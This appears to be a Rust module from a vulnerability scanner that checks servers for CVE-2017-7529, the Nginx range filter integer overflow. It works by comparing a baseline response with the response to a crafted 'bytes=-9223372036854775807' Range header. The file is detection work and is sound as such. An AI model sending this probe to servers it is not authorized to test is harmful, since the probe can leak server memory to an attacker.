use crate::checks::{fetch, record, Check, Meta, RunContext};
use crate::http::Request;
use crate::verdict::{CheckResult, Evidence, Verdict};

pub struct RangeOverflow;

static META: Meta = Meta {
    id: "cve-2017-7529",
    cve: "CVE-2017-7529",
    title: "Nginx range filter integer overflow",
    description: "Sends an oversized negative Range header and compares the 206 body against the baseline to spot the memory leak.",
};

static OVERFLOW_RANGE: &str = "bytes=-9223372036854775807";

impl Check for RangeOverflow {
    fn id(&self) -> &'static str {
        META.id
    }

    fn cve(&self) -> &'static str {
        META.cve
    }

    fn title(&self) -> &'static str {
        META.title
    }

    fn description(&self) -> &'static str {
        META.description
    }

    fn run(&self, ctx: &RunContext) -> CheckResult {
        let baseline_request = Request::get("/");
        let baseline = match fetch(ctx, &baseline_request) {
            Ok(response) => response,
            Err(err) => {
                return CheckResult::new(
                    META.id,
                    META.cve,
                    META.title,
                    Verdict::Unknown,
                    format!("baseline probe failed: {err}"),
                )
                .with_evidence(vec![Evidence::new(baseline_request.excerpt(), err)]);
            }
        };
        let probe_request = Request::get("/").with_header("Range", OVERFLOW_RANGE);
        let probe = match fetch(ctx, &probe_request) {
            Ok(response) => response,
            Err(err) => {
                return CheckResult::new(
                    META.id,
                    META.cve,
                    META.title,
                    Verdict::Unknown,
                    format!("range probe failed: {err}"),
                )
                .with_evidence(vec![
                    record(&baseline_request, &baseline),
                    Evidence::new(probe_request.excerpt(), err),
                ]);
            }
        };
        let evidence = vec![
            record(&baseline_request, &baseline),
            record(&probe_request, &probe),
        ];
        if probe.status >= 500 {
            return CheckResult::new(
                META.id,
                META.cve,
                META.title,
                Verdict::Unknown,
                format!("range probe answered with status {}", probe.status),
            )
            .with_evidence(evidence);
        }
        if probe.status == 206 && probe.body.len() > baseline.body.len() {
            return CheckResult::new(
                META.id,
                META.cve,
                META.title,
                Verdict::Vulnerable,
                format!(
                    "range probe leaked {} extra bytes (206 with {} bytes vs {} baseline)",
                    probe.body.len() - baseline.body.len(),
                    probe.body.len(),
                    baseline.body.len()
                ),
            )
            .with_evidence(evidence);
        }
        CheckResult::new(
            META.id,
            META.cve,
            META.title,
            Verdict::Patched,
            format!("no overflow leak observed (status {})", probe.status),
        )
        .with_evidence(evidence)
    }
}
